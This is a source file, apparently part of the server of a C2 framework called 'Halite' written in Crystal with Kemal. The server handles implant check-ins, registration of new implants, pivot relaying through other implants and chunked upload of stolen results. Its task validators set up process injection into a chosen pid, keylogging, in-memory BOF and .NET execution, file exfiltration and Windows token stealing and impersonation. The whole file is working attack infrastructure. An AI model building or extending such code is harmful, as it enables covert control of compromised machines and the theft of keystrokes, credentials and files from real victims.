require "kemal"
require "json"
require "./models"

module Halite
  # Result of the transport-agnostic check-in core: a framed wire body
  # (KIND_RESPONSE, or RS_ERROR-only on failure) plus the human-readable
  # message for the transports that stash it (Kemal's 404 re-render).
  # *agent_id* is filled on the success paths (the DNS listener stores it on
  # its reassembly session so it can attribute streamed transfer-progress
  # events to the right implant); error replies leave it nil.
  record CheckinReply, status : Int32, body : Bytes, error : String?,
    agent_id : String? = nil

  # ---------------------------------------------------------- response helpers

  # Writes a JSON response built with JSON::Builder.
  private def self.json(env, status = 200, &)
    env.response.content_type = "application/json"
    env.response.status_code = status
    env.response << JSON.build { |b| yield b }
  end

  private def self.error(env, status : Int, message : String)
    # Stash the message so the custom `error 404` handler can re-render it:
    # Kemal raises its CustomException for any handler that leaves the status
    # at 404, discarding the buffered body and invoking the registered 404
    # handler (whose default is an HTML page).
    env.set("halite_error", message) if status == 404
    json(env, status) do |b|
      b.object { b.field "error", message }
    end
  end

  private def self.parse_json_body(env) : JSON::Any?
    raw = env.params.raw_body
    return nil if raw.empty?
    JSON.parse(raw)
  rescue JSON::ParseException
    nil
  end

  private def self.truncate(text : String, max_bytes : Int32) : String
    return text if text.bytesize <= max_bytes
    bytes = text.to_slice
    # Back off to a UTF-8 character boundary so the slice stays valid.
    end_index = max_bytes
    while end_index > 0 && (bytes[end_index - 1] & 0xC0_u8) == 0x80_u8
      end_index -= 1
    end
    String.new(bytes[0, end_index])
  end

  # Sanitizes an operator-chosen payload file name: strips path components
  # and disallowed characters (the name rides in a Content-Disposition
  # header), falling back to *fallback* when nothing usable remains.
  private def self.sanitize_payload_name(name : String, fallback : String) : String
    cleaned = File.basename(name).gsub(/[^A-Za-z0-9._-]/, "")
    cleaned = cleaned[0, 128] if cleaned.size > 128
    cleaned.empty? ? fallback : cleaned
  end

  private def self.query_int(env, name : String, default : Int32) : Int32
    raw = env.params.query[name]?
    return default unless raw
    raw.to_i? || default
  end

  # Listener record plus its live socket status from the ListenerManager.
  # The runtime fields are appended through the block so the object isn't
  # nested (Listener#to_json writes the surrounding braces itself).
  private def self.listener_json(b, listener : Listener)
    listener.to_json(b) do
      b.field "listening", listener_manager.listening?(listener.id)
      b.field "bind_error", listener_manager.bind_error(listener.id)
    end
  end

  # Public: the listener sockets (ListenerHandler) need it too. Kemal route
  # envs and raw HTTP::Server contexts are the same type.
  def self.client_ip(env) : String?
    address = env.remote_address
    address.is_a?(Socket::IPAddress) ? address.address : nil
  end

  # ------------------------------------------------------------- registration

  def self.register_routes
    register_error_handlers
    register_implant_routes
    register_client_routes
    register_ws_routes
  end

  # Kemal's default 404 handler renders an HTML page, and it hijacks *any*
  # response left at status 404: the buffered body is discarded and the
  # HTML page is written instead (which also ended keep-alive connections).
  # This replacement re-renders the error stashed by .error — as a wire
  # error frame when the request came in on the implant check-in path
  # (see .register_implant_routes) — and falls back to JSON / a generic
  # message for routes that did not match at all.
  private def self.register_error_handlers
    error 404 do |env|
      stored = env.get?("halite_error")
      message = stored.is_a?(String) ? stored : "not found"
      if env.get?("halite_binary").is_a?(Bool)
        env.response.content_type = "application/octet-stream"
        env.response.write Wire.error_frame(message)
        String.new
      else
        env.response.content_type = "application/json"
        JSON.build { |b| b.object { b.field "error", message } }
      end
    end
  end

  # ------------------------------------------------------------------ implant

  private def self.register_implant_routes
    # The main port answers check-ins too — a bypass that keeps working even
    # when a listener is disabled or its socket failed to bind. Listener
    # sockets (see ListenerManager) serve the same path with strict
    # attribution enforced by .process_checkin.
    post "/api/v1/implant/checkin" do |env|
      reply = process_checkin(env.request.headers["X-Agent-Key"]?,
        env.params.raw_body.to_slice, nil, client_ip(env))
      env.response.content_type = "application/octet-stream"
      env.response.status_code = reply.status
      # Kemal's error-404 handler re-renders ANY 404 response (see
      # .register_error_handlers): stash the message plus the binary flag so
      # the check-in's own RS_ERROR frame survives instead of being replaced.
      if reply.status == 404 && reply.error
        env.set("halite_error", reply.error)
        env.set("halite_binary", true)
      else
        # Pin the length (the 404 branch re-renders, so its length is set
        # when the error handler writes): without it Crystal's ResponseWriter
        # falls back to chunked encoding once the body crosses its 32 KiB
        # buffer, and the implant's one-shot HTTP client — which only
        # understands Content-Length — would see the chunk framing in the
        # body and fail the HLT magic check.
        env.response.content_length = reply.body.bytesize.to_i64
      end
      env.response.write reply.body
    end
  end

  # Transport-agnostic check-in core shared by the main port, every listener
  # socket and the DNS transport. *header_key* is the X-Agent-Key header
  # (HTTP transports) or nil (DNS: the key rides in the frame as CI_KEY,
  # which is the fallback below). *listener_id* is nil for main-port traffic
  # (bypass: no attribution, no gating); otherwise the request arrived on
  # that listener's socket and the agent must belong to it — agents created
  # before listeners existed (listener_id NULL) are accepted anywhere.
  # *task_byte_budget* caps the total serialized size of dispatched tasks
  # (DNS: keeps one response inside the transport's chunk caps); overflow
  # tasks stay queued for the next check-in. HTTP passes nil (unlimited).
  # *body* is the raw Halite frame (header + check-in TLV stream); the reply
  # body is always a framed wire response.
  #
  # Beacon->beacon pivot (docs/protocol.md "Pivoting"): *relay_parent* is
  # the id of the agent that relayed this frame through its pivot listener
  # (nil for direct connections). CI_RELAY records in the body carry OTHER
  # implants' complete check-in frames; each is run through this same
  # pipeline recursively and its reply wrapped back as an RS_RELAY record
  # on THIS response. Relay bookkeeping is transient: a child's exchange
  # is one parent check-in, so REL_ID only needs to be unique within the
  # parent's in-flight slots — no server-side relay table.
  def self.process_checkin(header_key : String?, body : Bytes,
                           listener_id : String?, client_ip : String?,
                           task_byte_budget : Int64? = nil,
                           relay_parent : String? = nil) : CheckinReply
    payload = Bytes.empty
    checkin =
      begin
        kind, p = Wire.parse_frame(body)
        payload = p
        unless kind == Wire::KIND_CHECKIN
          raise Wire::Error.new("expected a check-in frame, got kind #{kind}")
        end
        Wire.parse_checkin(payload)
      rescue Wire::Error
        nil
      end
    unless checkin
      message = "invalid wire frame"
      return CheckinReply.new(400, Wire.error_frame(message), message)
    end

    # Relay pre-pass over the same body slice: parse_checkin skips CI_RELAY
    # (0x40) as an unknown tag, so a MIXED check-in — the relaying agent's
    # own records plus relayed child frames — parses unchanged here.
    relays = Wire.parse_relays(payload)

    agent_id = checkin.agent_id
    if agent_id.nil? || agent_id.empty?
      # No identity yet — a server-built payload registers itself here.
      # A relayed registration attributes the fresh agent to the relaying
      # agent (the child's listener gating applies below as usual).
      return register_from_payload(checkin, listener_id, client_ip, relay_parent)
    end

    agent = store.agent(agent_id)
    unless agent
      message = "unknown agent"
      return CheckinReply.new(404, Wire.error_frame(message), message)
    end

    if listener_id
      # Re-read the row: the socket may be mid-close after a disable, and a
      # deleted listener must not keep serving its agents.
      listener = store.listener(listener_id)
      if listener.nil? || !listener.enabled
        message = "listener disabled"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
      if (owned = agent.listener_id) && owned != listener_id
        message = "wrong listener"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
    end

    key = header_key || checkin.key
    unless key == agent.key
      message = "bad agent key"
      return CheckinReply.new(401, Wire.error_frame(message), message)
    end

    # first_seen flips from NULL on the first check-in: that is when the
    # provisioned record gets initialized with the implant's identity.
    # Pivot attribution comes first so the agent_updated broadcast below
    # already carries the parent (docs/protocol.md "Pivoting").
    if (parent = relay_parent) && parent != agent_id &&
       agent.parent_agent_id.nil?
      # Set ONCE: a later direct (or differently relayed) check-in never
      # rewrites it; the self-relay guard keeps a looped frame from
      # attributing an agent to itself.
      store.set_agent_parent(agent_id, parent)
    end
    initialized = !agent.first_seen.nil?
    store.touch_agent(agent_id, client_ip, checkin.os_info)

    unless initialized
      if fresh = store.agent(agent_id)
        hub.broadcast do |b|
          b.object do
            b.field "type", "agent_updated"
            b.field "agent" { fresh.to_json(b) }
          end
        end
      end
    end

    unless checkin.results.empty?
      checkin.results.each do |result|
        ingest_result(agent_id, result)
      end
      # Ingesting a sleep result may have just moved the beacon interval;
      # re-read the row so THIS response carries the fresh values instead
      # of the snapshot loaded at the top of the request (the implant
      # overwrites its local sleep/jitter from every response).
      agent = store.agent(agent_id) || agent
    end

    # Chunked result upload (docs/protocol.md "Chunked result uploads"): a
    # check-in may carry one raw slice of a result record too big for the
    # transport to send whole (a screenshot over DNS, say). Slices
    # reassemble per agent, persisted across server restarts; the completed
    # record is ingested exactly like one from `results`. One upload per
    # agent is in flight:
    #   offset == received  -> append the slice (the normal case)
    #   offset == 0         -> restart the upload from byte zero (this also
    #                          replaces a retained COMPLETED session)
    #   offset <  received  -> duplicate retransmission: ack, do not append
    #   offset >  received  -> gap: ack with the server's `received`, which
    #                          tells the implant where to resume from
    # The completed session is RETAINED (not dropped) until the next upload
    # starts: a retransmitted final slice — its `complete` ack was lost —
    # re-acks completion WITHOUT re-ingesting, so the implant is never forced
    # into a full re-upload of the whole result.
    upload_task_id : Int64? = nil
    upload_received = 0_i64
    upload_complete = false
    if (up = checkin.upload) && up.total > 0 && up.offset >= 0
      state = store.upload_state(agent_id)
      if state.nil? || up.offset == 0_i64 || state.task_id != up.task_id
        # Fresh upload: restart at byte zero, or replace the previous
        # (possibly completed) session for this agent.
        state = Store::UploadState.new(up.task_id, up.total, Bytes.empty)
      end
      already_complete = state.received >= state.total
      if up.offset == state.received && !already_complete
        state.data = state.data + up.data
        store.upload_save(agent_id, state.task_id, state.total, state.data)
      end
      upload_task_id = state.task_id
      upload_received = state.received
      upload_complete = upload_received >= state.total
      if upload_complete && !already_complete
        # This append crossed the total: ingest the reassembled result
        # record exactly once. Retransmissions after this point only
        # re-ack.
        begin
          ingest_result(agent_id, Wire.result_json(state.data))
        rescue Wire::Error
          # Corrupt reassembly: let the operator see the task unfinished
          # rather than looping on a bad upload.
          store.log_event(agent_id, "orphan_result",
            JSON::Any.new({"task_id" => JSON::Any.new(up.task_id)}))
        end
      end
    end

    hub.broadcast do |b|
      b.object do
        b.field "type", "agent_checkin"
        b.field "agent_id", agent_id
        b.field "listener_id", listener_id
        b.field "at", Time.utc.to_rfc3339
      end
    end

    # Webhook hook point (docs/protocol.md "Webhooks"): noisy by design —
    # only webhooks that explicitly list agent_checkin receive it.
    webhooks.emit("agent_checkin", agent_id: agent_id, subject: agent.name,
      detail: JSON::Any.new({
        "agent_id"    => JSON::Any.new(agent_id),
        "listener_id" => JSON::Any.new(listener_id || "main"),
      }))

    tasks = store.dispatch_tasks(agent_id, config.checkin_task_limit, task_byte_budget)
    tasks.each do |task|
      hub.broadcast do |b|
        b.object do
          b.field "type", "task_dispatched"
          b.field "task" { task.to_json(b) }
        end
      end
      # Persistent console transcript (docs/protocol.md "Session state"):
      # the dispatch line a client replaying the session would show.
      store.session_log(agent_id, 1, session_dispatch_line(task))
    end

    ack =
      if upload_task_id
        Wire::UploadAck.new(upload_task_id,
          upload_complete ? Wire::ACK_STATUS_COMPLETE : Wire::ACK_STATUS_RECEIVED,
          upload_received)
      end

    # Pivot relay: run each relayed child frame through THIS pipeline
    # (recursion — a child relaying a grandchild works the same way). The
    # child's key rides in its own frame (CI_KEY), so header_key is nil;
    # client_ip is the relaying connection's (the only one visible); the
    # child's listener attribution falls out of passing *this* listener_id
    # down (gating applies to the nested call too). Any failure inside the
    # nested call — unknown agent, bad key, malformed frame — comes back
    # as an error reply frame and wraps into RS_RELAY exactly like a
    # success: the parent writes it to the child's socket and the parent
    # session carries on.
    relay_replies = [] of Wire::RelayRecord
    relays.each do |relay|
      nested = process_checkin(nil, relay.frame, listener_id, client_ip,
        task_byte_budget, agent_id)
      # nested.body is a COMPLETE response frame (header included) —
      # RS_RELAY's REL_FRAME carries it verbatim.
      relay_replies << Wire::RelayRecord.new(relay.rel_id, nested.body)
    end

    body = Wire.build_response(agent.sleep, agent.jitter, tasks, ack: ack,
      relays: relay_replies)
    CheckinReply.new(200, body, nil, agent_id)
  end

  # First check-in of a server-built payload: the frame carries its payload
  # id (baked in at build time) plus its identity block, and the agent record
  # is created HERE — named after the implant's hostname — with a freshly
  # minted key that rides back as RS_AGENT_ID/RS_KEY (once; the implant keeps
  # it for every later check-in). Every later check-in of the same
  # registration registers a new agent: cloned payloads are new implants.
  # *relay_parent* attributes a registration that arrived relayed through
  # another agent's pivot listener (docs/protocol.md "Pivoting").
  private def self.register_from_payload(checkin : Wire::Checkin, listener_id : String?,
                                         client_ip : String?,
                                         relay_parent : String? = nil) : CheckinReply
    payload_id = checkin.payload_id
    unless payload_id
      message = "agent_id or payload_id is required"
      return CheckinReply.new(400, Wire.error_frame(message), message)
    end

    payload = store.payload(payload_id.to_i64)
    unless payload
      message = "unknown payload"
      return CheckinReply.new(404, Wire.error_frame(message), message)
    end

    if listener_id
      # Same gating as an established agent: the row is re-read (the socket
      # may be mid-close), and a payload attributed to another listener is
      # rejected. Unattributed payloads (listener deleted) fit anywhere.
      listener = store.listener(listener_id)
      unless listener && listener.enabled
        message = "listener disabled"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
      if (owned = payload.listener_id) && owned != listener_id
        message = "wrong listener"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
    end

    os_info = checkin.os_info
    hostname = os_info.try(&.as_h?).try(&.["hostname"]?).try(&.as_s?)
    name = hostname ? truncate(hostname.strip, 128) : String.new
    name = "payload-#{payload.id}" if name.empty?

    agent = store.create_agent(name, payload.sleep, payload.jitter, "",
      payload.listener_id, parent_id: relay_parent)
    # Registration *is* the first check-in: initialize the record right away
    # (first_seen, hostname/username/os_info, connection ip).
    store.touch_agent(agent.id, client_ip, os_info)
    store.set_payload_agent(payload.id, agent.id)

    if fresh = store.agent(agent.id)
      hub.broadcast do |b|
        b.object do
          b.field "type", "agent_created"
          b.field "agent" { fresh.to_json(b) }
        end
      end
    end

    # Webhook hook point (docs/protocol.md "Webhooks"): a brand-new implant
    # checked in. No events audit row — the hub broadcast above is the
    # record of it; only webhook *failures* land in the events table.
    webhooks.emit("agent_registered", agent_id: agent.id, subject: name,
      detail: JSON::Any.new({
        "agent_id" => JSON::Any.new(agent.id),
        "name"     => JSON::Any.new(name),
        "ip"       => JSON::Any.new(client_ip || "?"),
      }))

    # The minted key is issued here and never listed again.
    body = Wire.build_response(agent.sleep, agent.jitter, [] of Task,
      issued: {agent.id, agent.key})
    CheckinReply.new(200, body, nil, agent.id)
  end

  # Records one result from a check-in body and broadcasts its completion.
  private def self.ingest_result(agent_id : String, result : JSON::Any) : Nil
    return unless result.as_h?

    task_id = result["task_id"]?.try &.as_i64?
    return unless task_id

    status = result["status"]?.try &.as_s? || "done"
    status = "failed" unless status == "done" || status == "failed"
    exit_code = result["exit_code"]?.try &.as_i?.try &.to_i
    stdout = truncate(result["stdout"]?.try &.as_s? || "", config.max_result_bytes)
    stderr = truncate(result["stderr"]?.try &.as_s? || "", config.max_result_bytes)
    data_b64 = result["data_b64"]?.try &.as_s?
    # A BOF file exfil (CALLBACK_FILE*) names its payload; the download
    # task's name comes from the task's path arg instead (session_record).
    filename = result["filename"]?.try &.as_s?
    if filename
      filename = truncate(filename, 256)
    end

    if pair = store.record_result(task_id, agent_id, status, exit_code, stdout, stderr, data_b64)
      # A sleep task the implant acknowledged changes its beacon interval.
      # Persist it on the agent row, or the next check-in would hand back
      # the old values and the implant would revert (it re-reads sleep and
      # jitter from every response).
      task = pair[:task]
      if task.type == "sleep" && status == "done"
        if args = task.args.as_h?
          seconds = args["seconds"]?.try &.as_i?
          jitter = args["jitter"]?.try &.as_i?
          seconds = seconds.clamp(1, 86_400) if seconds
          jitter = jitter.clamp(0, 100) if jitter
          store.update_agent(agent_id, sleep_sec: seconds, jitter_pct: jitter) if seconds || jitter
        end
      end

      # Persistent session state (docs/protocol.md "Session state"): the
      # console transcript line plus the per-type snapshots (ps / enum_dir /
      # cd) the client replays when it (re)selects this implant.
      session_record(agent_id, task, pair[:result], status, filename)

      store.log_event(agent_id, "task_complete", JSON::Any.new({
        "task_id" => JSON::Any.new(task_id),
        "status"  => JSON::Any.new(status),
      }))
      hub.broadcast do |b|
        b.object do
          b.field "type", "task_complete"
          b.field "task" { pair[:task].to_json(b) }
          b.field "result" { pair[:result].to_json(b) }
        end
      end

      # Webhook hook point (docs/protocol.md "Webhooks"): the audit row
      # above keeps its historical kind ("task_complete" with the status in
      # the payload); the webhook kind is derived from the status, so a
      # failed task fires task_failed instead.
      webhooks.emit(status == "done" ? "task_complete" : "task_failed",
        agent_id: agent_id, subject: store.agent(agent_id).try(&.name),
        detail: JSON::Any.new({
          "task_id"   => JSON::Any.new(task_id),
          "task_type" => JSON::Any.new(task.type),
          "status"    => JSON::Any.new(status),
          "exit_code" => exit_code.nil? ? JSON::Any.new(nil.as(Int64?)) : JSON::Any.new(exit_code.to_i64),
        }))
    else
      # Result for a task that is unknown or already finished.
      store.log_event(agent_id, "orphan_result", JSON::Any.new({
        "task_id" => JSON::Any.new(task_id),
      }))
    end
  end

  # ------------------------------------------------------------ session state

  # JSON.parse without the exception (nil on malformed input).
  private def self.try_parse_json(text : String) : JSON::Any?
    JSON.parse(text)
  rescue JSON::ParseException
    nil
  end

  # The console transcript line for a dispatched task: task id, type and a
  # compact args preview (no args shows just the type).
  private def self.session_dispatch_line(task : Task) : String
    args = task.args.as_h?
    if args && !args.empty?
      "dispatched task ##{task.id} (#{task.type}) #{task.args.to_json}"
    else
      "dispatched task ##{task.id} (#{task.type})"
    end
  end

  # The one-line summary of a completed enum_dir listing for the console
  # transcript (the raw listing itself rides in agent_dir_listings); falls
  # back to the truncated raw stdout when the JSON does not parse.
  private def self.session_enum_dir_summary(stdout : String) : String
    if (parsed = try_parse_json(stdout)) && (obj = parsed.as_h?)
      entries = obj["entries"]?.try &.as_a? || [] of JSON::Any
      path = obj["path"]?.try &.as_s? || ""
      truncated = obj["truncated"]?.try &.as_bool? || false
      return String.build do |io|
        io << "enum_dir: " << entries.size << (entries.size == 1 ? " entry" : " entries")
        io << " at " << path
        io << " (truncated)" if truncated
      end
    end
    truncate(stdout, 512)
  end

  # Records the persistent session state for one ingested result: a console
  # transcript line (the output an operator console would have shown) plus
  # the per-type snapshots — `ps` stdout, enum_dir listings, the cd working
  # directory and the `downloads` table's pulled files (docs/protocol.md
  # "Session state").
  private def self.session_record(agent_id : String, task : Task, result : TaskResult, status : String, filename : String?) : Nil
    text = String.build do |io|
      io << "task ##{task.id} (#{task.type}) " << status << ":\n"
      if task.type == "enum_dir" && status == "done"
        io << session_enum_dir_summary(result.stdout) << "\n"
      else
        io << result.stdout
        io << "\n" unless result.stdout.empty? || result.stdout.ends_with?('\n')
        io << result.stderr
        io << "\n" unless result.stderr.empty? || result.stderr.ends_with?('\n')
      end
      if (code = result.exit_code) && code != 0
        io << "[exit code: #{code}]\n"
      end
    end
    store.session_log(agent_id, 1, text)

    case task.type
    when "ps"
      store.session_log_process(agent_id, task.id, task.created_at, result.stdout) if status == "done"
    when "enum_dir"
      if status == "done"
        # The resolved absolute path the implant reported (falls back to
        # the requested path when the listing JSON does not carry one).
        path = String.new
        if (parsed = try_parse_json(result.stdout)) && (obj = parsed.as_h?)
          path = obj["path"]?.try &.as_s? || String.new
        end
        if path.empty?
          path = task.args.as_h?.try(&.["path"]?.try &.as_s?) || String.new
        end
        store.session_log_listing(agent_id, path, task.id, task.created_at, result.stdout)
      end
    when "cd"
      # Same value the client remembers (the requested path, Cobalt
      # Strike style): the prompt shows what the operator typed.
      if status == "done"
        if (args = task.args.as_h?)
          if (cwd = args["path"]?.try &.as_s?) && !cwd.empty?
            store.session_set_cwd(agent_id, cwd)
          end
        end
      end
    when "download"
      # The pulled file itself: record it in the `downloads` table so the
      # client's Downloads tab serves it without touching
      # task_results.data_b64 (the result row keeps its base64 copy).
      # A re-run or re-reported result refreshes the row (upsert by
      # task_id). The implant omits RES_DATA for an empty file (the
      # result is still 'done'), so a missing payload records as size 0.
      if status == "done"
        bytes = Bytes.empty
        if (b64 = result.data_b64)
          bytes =
            begin
              Base64.decode_string(b64).to_slice
            rescue Base64::Error | ArgumentError
              Bytes.empty # malformed base64: record the download as empty
            end
        end
        path = task.args.as_h?.try(&.["path"]?.try &.as_s?) || String.new
        store.record_download(agent_id, task.id, path, bytes)
      end
    when "bof"
      # A BOF that exfiltrated a file through the CALLBACK_FILE* shims
      # (implant/src/bof.c) reports it as RES_DATA + RES_FILENAME; land it
      # in the `downloads` table exactly like a `download` result (same
      # basename / sha256 / upsert-by-task rules), so the client's
      # Downloads tab serves it with no extra step. A BOF that only
      # printed output has no data_b64 and records nothing.
      if status == "done" && (b64 = result.data_b64)
        bytes =
          begin
            Base64.decode_string(b64).to_slice
          rescue Base64::Error | ArgumentError
            Bytes.empty # malformed base64: record the download as empty
          end
        name = filename
        name = "bof_#{task.id}.bin" if name.nil? || name.empty?
        store.record_download(agent_id, task.id, name, bytes)
      end
    end
  end

  # Records an operator-authentication event (successful login or a failed
  # attempt) in the audit table AND on the hub, so operator clients show
  # user logins live in their Event Log tab. Server-side event: no agent.
  private def self.record_login_event(kind : String, username : String, ip : String?) : Nil
    store.log_event(nil, kind, JSON::Any.new({
      "username" => JSON::Any.new(username),
      "ip"       => JSON::Any.new(ip || "?"),
    }))
    hub.broadcast do |b|
      b.object do
        b.field "type", kind
        b.field "username", username
        b.field "ip", ip || "?"
        b.field "at", Time.utc.to_rfc3339
      end
    end
    # Webhook hook point (docs/protocol.md "Webhooks").
    webhooks.emit(kind, subject: username, detail: JSON::Any.new({
      "username" => JSON::Any.new(username),
      "ip"       => JSON::Any.new(ip || "?"),
    }))
  end

  # Inject blob cap (mirrors the implant's IMPLANT_MAX_FILE).
  INJECT_MAX_BYTES = 4_i64 * 1024 * 1024

  # Validates `inject` task args (docs/protocol.md "Task types"): method +
  # pid are required, and the blob to inject comes from exactly ONE of
  #   - payload_id: that payload's built 'bin' artifact (read from the
  #     build dir at dispatch time, wire.cr task_record), or
  #   - data_b64: a blob file the client uploaded (same flow as `upload`).
  # Checking at creation gives the operator an immediate 400 instead of
  # a dispatched-then-failed task. Args are stored UNCHANGED: the client
  # matches task events by args, and a baked-in data_b64 would bloat
  # the DB row. Returns an error message, or nil when valid.
  private def self.validate_inject_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    method = h["method"]?.try &.as_s?
    unless method && INJECT_METHODS.includes?(method)
      return "inject method must be one of: #{INJECT_METHODS.join(", ")}"
    end
    pid = h["pid"]?.try &.as_i?
    return "inject requires an integer 'pid'" unless pid && pid > 0

    has_id = !h["payload_id"]?.nil?
    has_b64 = !h["data_b64"]?.nil?
    if has_id == has_b64
      return "inject requires exactly one of payload_id or data_b64"
    end

    if has_id
      payload_id = h["payload_id"]?.try &.as_i?
      return "payload_id must be an integer" unless payload_id
      payload = store.payload(payload_id.to_i64)
      return "payload #{payload_id} not found" unless payload
      unless payload.status == "ready"
        return "payload #{payload_id} is not injectable (status: #{payload.status})"
      end
      unless payload.artifact == "bin"
        return "inject requires a 'bin' artifact " \
               "(payload #{payload_id} is '#{payload.artifact}')"
      end
      path = Builder.payload_file(payload.id, "bin")
      return "payload #{payload_id} artifact not found on disk" unless File.file?(path)
      size = File.size(path).to_i64
      if size > INJECT_MAX_BYTES
        return "payload #{payload_id} artifact too large " \
               "(#{size} > #{INJECT_MAX_BYTES})"
      end
    else
      b64 = h["data_b64"]?.try &.as_s?
      return "data_b64 must be a string" unless b64
      decoded =
        begin
          Base64.decode_string(b64).to_slice
        rescue Base64::Error | ArgumentError
          return "data_b64 is not valid base64"
        end
      if decoded.bytesize.to_i64 > INJECT_MAX_BYTES
        return "data_b64 too large (#{decoded.bytesize} > #{INJECT_MAX_BYTES})"
      end
    end

    nil
  end

  # Validates `keylog` task args (docs/protocol.md "Task types"): action
  # is required and one of start/stop/flush; interval (auto-flush period)
  # and max (buffer cap) are optional positive integers. Checking at
  # creation gives the operator an immediate 400 instead of a
  # dispatched-then-failed task. Args are stored UNCHANGED. Returns an
  # error message, or nil when valid.
  private def self.validate_keylog_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    action = h["action"]?.try &.as_s?
    unless action == "start" || action == "stop" || action == "flush"
      return "keylog action must be one of: start, stop, flush"
    end
    if (v = h["interval"]?)
      n = v.raw.is_a?(Number) ? v.as_i? : nil
      return "keylog 'interval' must be a positive integer" unless n && n > 0
    end
    if (v = h["max"]?)
      n = v.raw.is_a?(Number) ? v.as_i? : nil
      return "keylog 'max' must be a positive integer" unless n && n > 0
    end

    nil
  end

  # Stored-BOF cap. The implant's loader itself tolerates up to
  # IMPLANT_MAX_FILE (4 MiB), but objects this large are pathological for
  # an in-memory tool; keep uploads to 1 MiB.
  BOFS_MAX_BYTES = 1_i64 * 1024 * 1024

  # bof pack-format chars (docs/protocol.md "BOFs"): one per argv entry,
  # selecting the datap-blob field layout the implant packs (z = ANSI
  # string, Z = wide, i = int32, s = short, b = raw blob) - the same char
  # set stock CS bof_pack schemas use.
  BOF_FORMAT_CHARS = "zZisb"

  # Validates `bof` task args (docs/protocol.md "BOFs"): the COFF object
  # comes from exactly ONE of
  #   - bof_id: a stored object from the bofs table (its bytes are read at
  #     dispatch time, wire.cr task_record — same flow as inject), or
  #   - data_b64: an object file the client uploaded inline (same flow as
  #     inject's data_b64).
  # "args" (an optional string array) rides the argv list and is coerced
  # leniently at dispatch (put_arg_list), so it needs no check here.
  # "format" (optional) is the bof_pack schema - one char per arg - and
  # rides TK_PATH at dispatch; its length must match the args count.
  # Checking at creation gives the operator an immediate 400 instead of a
  # dispatched-then-failed task. Args are stored UNCHANGED: the client
  # matches task events by args. Returns an error message, or nil when
  # valid.
  private def self.validate_bof_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    has_id = !h["bof_id"]?.nil?
    has_b64 = !h["data_b64"]?.nil?
    if has_id == has_b64
      return "bof requires exactly one of bof_id or data_b64"
    end

    if has_id
      bof_id = h["bof_id"]?.try &.as_i?
      return "bof_id must be an integer" unless bof_id
      return "bof #{bof_id} not found" unless store.bof(bof_id.to_i64)
    else
      b64 = h["data_b64"]?.try &.as_s?
      return "data_b64 must be a string" unless b64
      decoded =
        begin
          Base64.decode_string(b64).to_slice
        rescue Base64::Error | ArgumentError
          return "data_b64 is not valid base64"
        end
      if decoded.bytesize.to_i64 > BOFS_MAX_BYTES
        return "data_b64 too large (#{decoded.bytesize} > #{BOFS_MAX_BYTES})"
      end
    end

    # The bof_pack schema: one char per argv entry (the client's `bof`
    # command builds it from i:/s:/Z:/b:/z: token prefixes). The implant
    # packs each argument per its char and fails a value that does not
    # parse; a length mismatch against the args count would mispack, so
    # reject it here (the implant re-checks at dispatch).
    if (fmt = h["format"]?)
      format = fmt.try &.as_s?
      return "format must be a string" unless format
      unless format.each_char.all? { |c| BOF_FORMAT_CHARS.includes?(c.to_s) }
        return "format chars must be one of #{BOF_FORMAT_CHARS} (got '#{format}')"
      end
      arg_count = h["args"]?.try &.as_a?.try(&.size) || 0
      unless format.bytesize == arg_count
        return "format length (#{format.bytesize}) must match the args count (#{arg_count})"
      end
    end

    nil
  end

  # Validates `dotnet` task args (docs/protocol.md "Dotnet"): the mode is a
  # REQUIRED "inline" | "subproc" string, and the .NET file comes from
  # exactly ONE of
  #   - dotnet_id: a stored file from the dotnets table (its bytes are read
  #     at dispatch time, wire.cr task_record — the bof precedent), or
  #   - data_b64: a file the client shipped inline (same flow as bof's).
  # No size cap: the stored/uploaded blob simply scales (the dotnets table
  # comment). "args" (an optional string array) rides the argv list and is
  # coerced leniently at dispatch (put_arg_list), so it needs no check here.
  # Checking at creation gives the operator an immediate 400 instead of a
  # dispatched-then-failed task. Args are stored UNCHANGED. Returns an error
  # message, or nil when valid.
  private def self.validate_dotnet_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    mode = h["mode"]?.try &.as_s?
    return "dotnet requires a mode (inline or subproc)" if mode.nil?
    unless Halite::DOTNET_MODES.includes?(mode)
      return "dotnet mode must be inline or subproc (got '#{mode}')"
    end

    has_id = !h["dotnet_id"]?.nil?
    has_b64 = !h["data_b64"]?.nil?
    if has_id == has_b64
      return "dotnet requires exactly one of dotnet_id or data_b64"
    end

    if has_id
      dotnet_id = h["dotnet_id"]?.try &.as_i?
      return "dotnet_id must be an integer" unless dotnet_id
      return "dotnet #{dotnet_id} not found" unless store.dotnet(dotnet_id.to_i64)
    end
    # data_b64 needs no size check here (no cap); bad base64 rides through
    # to dispatch like bof's (the implant fails the task gracefully).

    nil
  end

  # Token vault slot count (mirrors the implant's TOKEN_VAULT_SLOTS; docs/
  # protocol.md "Token vault"). Slots are 1-based: the slot/pid rides the
  # wire's TK_PID slot, where 0 means absent (the pid convention).
  TOKEN_VAULT_SLOTS = 16_i64

  # Validates `token` task args (docs/protocol.md "Token vault"): action is
  # required and one of steal/impersonate/restore/list; steal takes an
  # optional positive pid (absent = the implant's own token) and an
  # optional label string; impersonate requires a 1-based slot within the
  # vault. Checking at creation gives the operator an immediate 400 instead
  # of a dispatched-then-failed task. Args are stored UNCHANGED. Returns an
  # error message, or nil when valid.
  private def self.validate_token_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    action = h["action"]?.try &.as_s?
    unless action == "steal" || action == "impersonate" ||
           action == "restore" || action == "list"
      return "token action must be one of: steal, impersonate, restore, list"
    end
    if action == "steal"
      if (v = h["pid"]?)
        n = v.raw.is_a?(Number) ? v.as_i? : nil
        return "token steal 'pid' must be a positive integer" unless n && n > 0
      end
      if (v = h["label"]?)
        return "token steal 'label' must be a string" unless v.as_s?
      end
    elsif action == "impersonate"
      n = h["slot"]?.try &.as_i?
      unless n && n >= 1 && n <= TOKEN_VAULT_SLOTS
        return "token impersonate requires a 'slot' (1-#{TOKEN_VAULT_SLOTS})"
      end
    end

    nil
  end

